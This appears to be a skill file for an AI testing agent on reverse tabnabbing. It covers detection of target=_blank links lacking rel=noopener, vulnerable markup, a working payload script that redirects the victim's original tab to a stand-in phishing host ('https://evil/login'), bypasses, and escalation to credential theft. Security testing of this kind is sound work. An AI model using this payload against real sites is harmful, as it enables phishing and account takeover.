---
name: tabnabbing
description: "Reverse tabnabbing testing. Use when a page renders attacker-controllable links that open with target=_blank and lack rel=noopener (forum posts, profiles, comments)."
metadata:
  user-invocable: "true"
---

# Tabnabbing

## Shortcut
Find a user-controllable link rendered with `target="_blank"` and no `rel="noopener"`. The opened page gets `window.opener` and can redirect the original tab to a phishing clone. Post a link to your page that does `window.opener.location = 'https://evil/login'`, and when the victim returns to the original tab they see a fake login.

## Detection
- Grep rendered HTML for `target="_blank"` without `rel` (or `rel=""`/`rel="noreferrer"` only).
- Open such a link; in your page's console, `window.opener` is non-null and settable = vulnerable.
- False positives: `rel="noopener"`/`noreferrer` present, or links to same-origin only, or modern browsers that default `_blank` to noopener (test the actual target's browser support/behavior). Needs `window.opener` reachable.

## Payloads
Vulnerable markup to look for:
```html
<a href="//attacker" target="_blank">click</a>       <!-- no rel -->
<a href="//attacker" target="_blank" rel="noreferrer">   <!-- still has opener -->
```
Attacker page hosted at the posted link:
```html
<script>if(window.opener){window.opener.location="https://evil/login";}</script>
```

## Bypasses
- `noreferrer` without `noopener` on some older browsers still exposes `opener`.
- If direct links are sanitized, use any sink that emits `target=_blank` (markdown renderer, auto-linkifier).

## Escalation & Impact
- Redirect the victim's original tab to a credential-phishing clone -> credential theft / ATO. Higher when the original site is a login-bearing app.
- Demonstrate the opener redirect working end-to-end.

## Tools
- Browser devtools (inspect `rel`/`window.opener`), Burp to grep responses for `target=_blank`.

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Tabnabbing
- https://owasp.org/www-community/attacks/Reverse_Tabnabbing
